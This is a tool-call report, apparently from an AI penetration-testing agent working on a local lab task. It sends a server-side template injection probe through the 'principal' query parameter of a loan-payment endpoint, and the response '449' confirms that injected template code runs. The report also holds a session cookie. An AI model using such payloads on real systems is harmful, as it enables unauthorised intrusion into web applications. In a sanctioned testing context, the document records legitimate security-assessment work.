# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-25
- **Identifier**: defined_vars_batch1_enum
- **Call ID**: 3JDer8OrzqVxl1nrvJTMYFyj5dk

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: "no"
method: GET
query-params: principal={%if user is defined%}{%print(1)%}{%endif%}{%if db is defined%}{%print(2)%}{%endif%}{%if loan is defined%}{%print(3)%}{%endif%}{%if payment is defined%}{%print(4)%}{%endif%}{%if engine is defined%}{%print(5)%}{%endif%}{%if query is defined%}{%print(6)%}{%endif%}{%if result is defined%}{%print(7)%}{%endif%}{%if model is defined%}{%print(8)%}{%endif%}{%if app is defined%}{%print(9)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (967 bytes):
GET /total_loan_payments?principal=%7B%25if+user+is+defined%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25if+db+is+defined%25%7D%7B%25print%282%29%25%7D%7B%25endif%25%7D%7B%25if+loan+is+defined%25%7D%7B%25print%283%29%25%7D%7B%25endif%25%7D%7B%25if+payment+is+defined%25%7D%7B%25print%284%29%25%7D%7B%25endif%25%7D%7B%25if+engine+is+defined%25%7D%7B%25print%285%29%25%7D%7B%25endif%25%7D%7B%25if+query+is+defined%25%7D%7B%25print%286%29%25%7D%7B%25endif%25%7D%7B%25if+result+is+defined%25%7D%7B%25print%287%29%25%7D%7B%25endif%25%7D%7B%25if+model+is+defined%25%7D%7B%25print%288%29%25%7D%7B%25endif%25%7D%7B%25if+app+is+defined%25%7D%7B%25print%289%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 94ns, connect: 304.101µs, server: 18.521185ms, total: 19.347916ms
[info] response: HTTP/1.1 200 OK (body size: 134)
[info] response packet [size:377] saved to /home/djx/yakit-projects/temp/http-response-314922999.txt
[info] response packet (377 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 08:04:21 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 134


        { "loan_principal": "449" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
